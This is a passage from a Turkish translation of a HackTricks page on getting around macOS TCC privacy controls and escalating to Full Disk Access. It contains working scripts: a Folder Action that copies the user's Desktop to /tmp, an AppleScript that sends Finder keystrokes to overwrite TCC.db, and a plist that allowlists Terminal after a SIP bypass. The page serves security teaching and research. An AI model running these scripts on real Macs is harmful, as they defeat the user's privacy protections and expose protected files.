app.doShellScript("cp -r $HOME/Desktop /tmp/desktop");
EOD

osacompile -l JavaScript -o "$HOME/Library/Scripts/Folder Action Scripts/script.scpt" "/tmp/script.js"

# Create folder action with System Events in "$HOME/Desktop"
osascript <<EOD
tell application "System Events"
    -- Ensure Folder Actions are enabled
    set folder actions enabled to true

    -- Define the path to the folder and the script
    set homeFolder to path to home folder as text
    set folderPath to homeFolder & "Desktop"
    set scriptPath to homeFolder & "Library:Scripts:Folder Action Scripts:script.scpt"

    -- Create or get the Folder Action for the Desktop
    if not (exists folder action folderPath) then
        make new folder action at end of folder actions with properties {name:folderPath, path:folderPath}
    end if
    set myFolderAction to folder action folderPath

    -- Attach the script to the Folder Action
    if not (exists script scriptPath of myFolderAction) then
        make new script at end of scripts of myFolderAction with properties {name:scriptPath, path:scriptPath}
    end if

    -- Enable the Folder Action and the script
    enable myFolderAction
end tell
EOD

# File operations in the folder should trigger the Folder Action
touch "$HOME/Desktop/file"
rm "$HOME/Desktop/file"
```

### <span class="translation-source-anchor" id="automation-se--accessibility-to-fda"></span>Otomasyon (SE) + Erişilebilirlik ile FDA

**`System Events`** üzerinde Otomasyon + Erişilebilirlik (`kTCCServicePostEvent` ve `kTCCServiceAccessibility` kullanılarak), **süreçlere tuş vuruşları göndermeyi** sağlar. Böylece Finder'ı kötüye kullanarak kullanıcının TCC.db dosyasını değiştirebilir veya rastgele bir uygulamaya FDA verebilirsiniz (bunun için parola istenebilir).

Finder ile kullanıcının TCC.db dosyasının üzerine yazma örneği:

```applescript
-- store the TCC.db file to copy in /tmp
osascript <<EOF
tell application "System Events"
    -- Open Finder
    tell application "Finder" to activate

    -- Open the /tmp directory
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke "/tmp"
    delay 1
    keystroke return
    delay 1

    -- Select and copy the file
    keystroke "TCC.db"
    delay 1
    keystroke "c" using {command down}
    delay 1

    -- Resolve $HOME environment variable
    set homePath to system attribute "HOME"

    -- Navigate to the Desktop directory under $HOME
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke homePath & "/Library/Application Support/com.apple.TCC"
    delay 1
    keystroke return
    delay 1

    -- Check if the file exists in the destination and delete if it does (need to send keystorke code: https://macbiblioblog.blogspot.com/2014/12/key-codes-for-function-and-special-keys.html)
    keystroke "TCC.db"
    delay 1
    keystroke return
    delay 1
    key code 51 using {command down}
    delay 1

    -- Paste the file
    keystroke "v" using {command down}
end tell
EOF
```

### <span class="translation-source-anchor" id="ktccserviceaccessibility-to-fda"></span>`kTCCServiceAccessibility` ile FDA\*

FDA'ya ayrıcalık yükseltmek\* veya örneğin bir tuş kaydedici çalıştırmak için Erişilebilirlik izinlerini kötüye kullanmaya yönelik bazı [**yükleri**](macos-tcc-payloads.md#accessibility) bu sayfada bulabilirsiniz.

### <span class="translation-source-anchor" id="endpoint-security-client-to-fda"></span>**Endpoint Security Client ile FDA**

**`kTCCServiceEndpointSecurityClient`** iznine sahipseniz FDA'nız vardır. Bitti.

### <span class="translation-source-anchor" id="system-policy-sysadmin-file-to-fda"></span>System Policy SysAdmin File ile FDA

**`kTCCServiceSystemPolicySysAdminFiles`** , bir kullanıcının ana klasörünü değiştiren **`NFSHomeDirectory`** özniteliğini **değiştirmeye** olanak tanır; dolayısıyla **TCC'yi atlatmaya** olanak tanır.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="user-tcc-db-to-fda"></span>Kullanıcı TCC veritabanından FDA'ya

**kullanıcı TCC** veritabanı üzerinde **yazma izinleri** edinmeniz, kendinize **`FDA`** izni vermenizi **sağlamaz** ; bunu yalnızca sistem veritabanında bulunan kayıt verebilir.

Ancak kendinize **`Automation rights to Finder`** **verebilir** ve FDA'ya yükseltmek için önceki tekniği kötüye kullanabilirsiniz\*.

### <span class="translation-source-anchor" id="fda-to-tcc-permissions"></span>**FDA'dan TCC izinlerine**

**Tam Disk Erişimi** , TCC'de **`kTCCServiceSystemPolicyAllFiles`** olarak adlandırılır.

Bunun gerçek bir ayrıcalık yükseltme olduğunu düşünmüyorum, ama belki işinize yarar: FDA'ya sahip bir programı denetliyorsanız, **kullanıcının TCC veritabanını değiştirebilir ve kendinize istediğiniz erişimi verebilirsiniz**. FDA izinlerinizi kaybetme ihtimaline karşı bu, kalıcılık sağlama tekniği olarak işe yarayabilir.

### <span class="translation-source-anchor" id="sip-bypass-to-tcc-bypass"></span>**SIP atlatmadan TCC'yi atlatmaya**

Sistemin **TCC veritabanı** **SIP** tarafından korunur; bu yüzden yalnızca **belirtilen yetkilere sahip süreçler değiştirebilir** . Bu nedenle, bir saldırgan bir **SIP atlatma** yöntemini **dosya** üzerinde bulursa (SIP tarafından kısıtlanan bir dosyayı değiştirebilirse), şunları yapabilir:

- Bir TCC veritabanının **korumasını kaldırabilir** ve kendisine tüm TCC izinlerini verebilir. Örneğin şu dosyalardan herhangi birini kötüye kullanabilir:
  - TCC sistem veritabanı
  - REG.db
  - MDMOverrides.plist

Ancak, **TCC'yi atlatmak için bu SIP atlatma yöntemini** kötüye kullanmanın başka bir yolu daha vardır: `/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist` dosyası, TCC istisnası gerektiren uygulamaların izin listesidir. Bu nedenle, bir saldırgan bu dosyanın **SIP korumasını kaldırabilir** ve **kendi uygulamasını** ekleyebilirse, uygulama TCC'yi atlatabilir.\
Örneğin, Terminal'i eklemek için:

```bash
# Get needed info
codesign -d -r- /System/Applications/Utilities/Terminal.app
```

AllowApplicationsList.plist:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>Services</key>
	<dict>
		<key>SystemPolicyAllFiles</key>
		<array>
			<dict>
				<key>CodeRequirement</key>
				<string>identifier &quot;com.apple.Terminal&quot; and anchor apple</string>
				<key>IdentifierType</key>
				<string>bundleID</string>
				<key>Identifier</key>
				<string>com.apple.Terminal</string>
			</dict>
		</array>
	</dict>
</dict>
</plist>
```

### <span class="translation-source-anchor" id="tcc-bypasses"></span>TCC Atlatmaları


{{#ref}}
macos-tcc-bypasses/
{{#endref}}



## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [macOS TCC.db'ye yakından bakış - Rainforest QA Blog](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive)
- [2] [maclTrack.command - com.apple.macl'yi izleme betiği (brunerd tarafından Gist)](https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command)
- [3] [com.apple.macl'yi izleme ve yönetme](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/)
- [4] [macOS TCC Kullanıcı Gizliliği Korumalarının Yanlışlıkla ve Tasarım Gereği Atlatılması](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [5] [Ana dizini değiştirme ve TCC'yi atlatma, diğer adıyla CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [6] [TCC'de SQL Enjeksiyonu: ve bunun (muhtemelen) neden bir güvenlik riski oluşturmadığı (bu kez)](https://wts.dev/posts/tcc-sql-injection/)
- [7] [macOS'te TCC.db'nin Konumu ve Edinilmesi](https://www.tccparser.com/en/blog/tcc-db-location-acquisition)
- [8] [macOS Uygulama Korumalı Alanını Yapılandırma](https://developer.apple.com/documentation/xcode/configuring-the-macos-app-sandbox)
- [9] [Kamera yetkisi](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.device.camera)
- [10] [Apple aygıtları için Gizlilik Tercihleri Politikası Denetimi aygıt yönetimi yükü ayarları](https://support.apple.com/guide/deployment/privacy-preferences-policy-control-payload-dep38df53c2a/web)
- [11] [Bir macOS saldırısının tuzaktan sistemin ele geçirilmesine kadar incelenmesi](https://www.microsoft.com/en-us/security/blog/2026/04/16/dissecting-sapphire-sleets-macos-intrusion-from-lure-to-compromise/)

{{#include ../../../../banners/hacktricks-training.md}}
